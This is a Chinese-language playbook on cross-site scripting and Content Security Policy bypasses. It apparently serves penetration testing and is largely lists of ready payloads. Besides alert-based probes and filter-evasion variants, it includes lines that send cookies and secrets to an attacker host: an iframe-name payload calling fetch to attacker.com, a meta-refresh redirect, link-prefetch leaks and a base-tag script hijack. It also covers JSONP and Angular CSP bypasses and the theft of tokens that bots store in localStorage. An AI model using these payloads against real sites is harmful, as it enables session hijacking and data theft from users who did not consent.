---
title: "XSS, DOM XSS & CSP Bypass Playbook"
domain: web
tags: [xss, dom-xss, csp, cross-site-scripting, sanitizer, mxss, svg, bypass, 跨站脚本, 前端漏洞, 绕过]
summary: "Context-driven XSS testing covering reflected/stored/DOM XSS sinks, filter evasion, and Content Security Policy (CSP) bypasses."
---

# XSS 跨站脚本完整方法论
> 融合来源：wgpsec/AboutSecurity（方法论主体 + CSP/DOM 深度技术）+ yaklang/hack-skills（攻击手册，见文末附录）。重复段已去重。
> 配套：（真实 CVE / HttpOnly 绕过 / XS-Leaks / 会话固定）、（mXSS/DOMPurify、框架 XSS、Trusted Types、Service Worker）、[upload-insecure-files.md](web/file-upload-traversal.md)（上传全路径）。
> 本文件自包含：WAF/过滤绕过与 CSP 绕过进阶、DOM Clobbering、mXSS、SVG XSS（原 xss-bypass-and-types.md）、CSP 架构与按指令绕过（原 csp-bypass-and-dom-xss.md）全部内联。

---

## Phase 0: 回显点发现（最先执行！）

1. 每个参数发送唯一标记（`xss123test`），在响应中搜索
2. 不仅检查 HTML body，也检查响应头（`Location:`, `Set-Cookie:`）
3. 常见：搜索结果页、错误页面、用户资料页

## Phase 1: 上下文分析（决定 payload）

| 上下文 | 示例 | 基础 Payload |
|--------|------|-------------|
| HTML 标签间 | `<div>INJECT</div>` | `<script>alert(1)</script>` |
| 属性值（双引号） | `<input value="INJECT">` | `" onfocus=alert(1) autofocus="` |
| 属性值（单引号） | `<input value='INJECT'>` | `' onfocus=alert(1) autofocus='` |
| JavaScript 字符串 | `var x="INJECT"` | `";alert(1)//` |
| URL/href | `<a href="INJECT">` | `javascript:alert(1)` |
| JS 模板字面量 | `` var x=`INJECT` `` | `${alert(1)}` 或 `` `+alert(1)+` `` |

**关键**：不同上下文需要不同 payload！先确定上下文再选择。

## Phase 2: 基础 XSS 测试

```
1. <script>alert(1)</script>
2. <img src=x onerror=alert(1)>      ← script 被过滤时
3. <svg onload=alert(1)>
4. " onfocus=alert(1) autofocus="    ← 属性注入
```

**验证**：检查响应 HTML 中 payload 是否被原样保留（未编码）。`<` 变成 `&lt;` → 已转义，换参数。

## Phase 3: 绕过与高级利用

遇到 WAF/过滤 → 下文对应 REF 章节

速查：
- `<script>` 被过滤 → `<img>`, `<svg>`, `<details>`, `<video>`
- `alert` 被过滤 → `confirm()`, `prompt()`, `print()`
- `()` 被过滤 → `` alert`1` ``
- CSP 限制 → 检查 `unsafe-inline` / nonce / JSONP 端点

## 注意事项
- **先测回显再测注入**：没有回显就没有 XSS
- **HTTP-only Cookie 无法通过 XSS 窃取**
- 记录每个参数的编码行为

---

## DOM XSS 深入分析

### Source 与 Sink 分类

**Source（按危险程度排序）：**

| 类别 | Source |
|------|--------|
| URL | `location.search` / `.hash` / `.href`, `document.URL`, `document.baseURI` |
| 跨窗口 | `window.name`（跨域保留）, `postMessage` |
| 存储 | `localStorage`, `sessionStorage`, `document.cookie` |
| 引用 | `document.referrer` |

**Sink（按危险等级排序）：**

| 等级 | Sink | 说明 |
|------|------|------|
| 最高危 | `eval()`, `Function()`, `setTimeout(str)`, `setInterval(str)` | 直接执行代码 |
| 高危 | `innerHTML`, `outerHTML`, `insertAdjacentHTML()`, `document.write()` | HTML 注入（innerHTML 不执行 `<script>` 但执行 `<img onerror>`） |
| 高危 | `$(userInput)`, `$.html()`, `$.parseHTML()`, `jQuery.globalEval()` | jQuery 特有 |
| 中危 | `location.href`, `location.assign()`, `window.open()`, `element.srcdoc` | URL 导航 |

### DOM XSS 审计方法

1. 搜索前端 JS 中所有 Sink 调用 → 2. 回溯参数来源是否用户可控 → 3. 检查中间过滤/编码

```javascript
// 典型易受攻击模式
var hash = location.hash.substring(1);
document.getElementById('output').innerHTML = hash;
// 利用: https://target.com/page#<img src=x onerror=alert(1)>
```

### window.name 跨域攻击

`window.name` 在跨域导航后仍然保留。攻击者可预设后让目标页面使用：

```html
<!-- 通过 iframe name 预设 -->
<iframe name="<img src=x onerror=fetch('https://attacker.com/?c='+document.cookie)>"
  src="https://target.com/page"></iframe>
```

若目标页面执行 `element.innerHTML = name`（隐式全局变量引用 `window.name`），即可触发 XSS。

### postMessage 消息验证缺陷

```javascript
// 易受攻击的监听器 - 无 origin 检查，直接写入 innerHTML
window.addEventListener('message', function(e) {
  document.getElementById('output').innerHTML = e.data;
});
```

攻击者通过 iframe 嵌入目标页面并发送恶意消息：

```html
<iframe src="https://target.com/page" id="f"></iframe>
<script>
  f.onload = () => f.contentWindow.postMessage('<img src=x onerror=alert(1)>', '*');
</script>
```

`data:` URI iframe 的 origin 为字符串 `"null"`，可绕过 `event.origin === "null"` 检查。

### 部分字段未过滤的存储型 DOM XSS

前端仅对部分字段做 DOMPurify 过滤，遗漏字段直接拼入 `innerHTML` 形成存储型 DOM XSS：

```javascript
card.innerHTML = `
  <div>${DOMPurify.sanitize(report.title)}</div>
  <div>${report.details}</div>  // 未过滤，可控 = 存储型 DOM XSS
`;
```

自动化机器人场景：Playwright 等预先在 localStorage 中设置 flag/token 后访问用户 URL，若目标页存在 DOM XSS 或允许 `javascript:` URI，可直接窃取预置数据。

---

## 标签被过滤
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

## 事件处理器替代
```html
onfocus autofocus
onmouseover
onanimationend style="animation-name:x"
onpointerover
```

## alert 被过滤
```javascript
confirm(1)
prompt(1)
print()
window['al'+'ert'](1)
top['al'+'ert'](1)
eval(atob('YWxlcnQoMSk='))
```

## 括号 `()` 被过滤
```html
<img src=x onerror=alert`1`>
<img src=x onerror="window.onerror=alert;throw 1">
```

## 大小写和编码绕过
```html
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
```

## 空格被过滤
```html
<svg/onload=alert(1)>
<img/src=x/onerror=alert(1)>
```

## 双写绕过（后端删除关键字）
```html
<scrscriptipt>alert(1)</scrscriptipt>
<img src=x ononerrorerror=alert(1)>
```

---

## CSP 绕过

检查响应头 `Content-Security-Policy`:
- `script-src 'unsafe-inline'` → 直接 `<script>alert(1)</script>`
- `script-src 'nonce-xxx'` → 找到页面中已有的 nonce 值
- `script-src *.google.com` → 利用 Google JSONP: `<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)">`
- 无 CSP → 直接注入
- `script-src 'self'` → 需要上传 JS 文件或找到同源 JSONP 端点

---

## CSP 分析方法

```bash
# 获取 CSP 头
curl -sI http://target/ | grep -i content-security-policy
```

| CSP 配置 | 绕过方法 |
|----------|----------|
| `script-src 'unsafe-inline'` | 直接 `<script>alert(1)</script>` |
| `script-src 'nonce-xxx'` | 页面中找已有 nonce，或 DOM 注入 |
| `script-src 'self'` | 上传 JS 文件到同源 / 找同源 JSONP |
| `script-src *.cdn.com` | CDN 上找可控 JS（Angular/jQuery callback） |
| `script-src 'strict-dynamic'` | 借助页面已有可信 script 创建新 script |
| `default-src 'none'` + 无 `base-uri` | `<base href="http://attacker/">` 劫持相对路径 |
| 无 CSP 头 | 直接注入 |

## JSONP 端点利用

```html
<!-- 利用 Google JSONP -->
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)"></script>

<!-- 利用 CDN 上的 Angular -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>
```

## 利用 `<base>` 标签

如果 CSP 没有 `base-uri` 限制：
```html
<base href="http://attacker.com/">
<!-- 页面中所有相对路径的 script src 都会从 attacker.com 加载 -->
```

## meta 标签 redirect

```html
<meta http-equiv="refresh" content="0;url=http://attacker.com/?c=document.cookie">
```

## 利用 `<link>` 预加载外带数据

```html
<link rel=prefetch href="http://attacker.com/?c=SECRET_DATA">
<link rel=dns-prefetch href="SECRET.attacker.com">
```

---
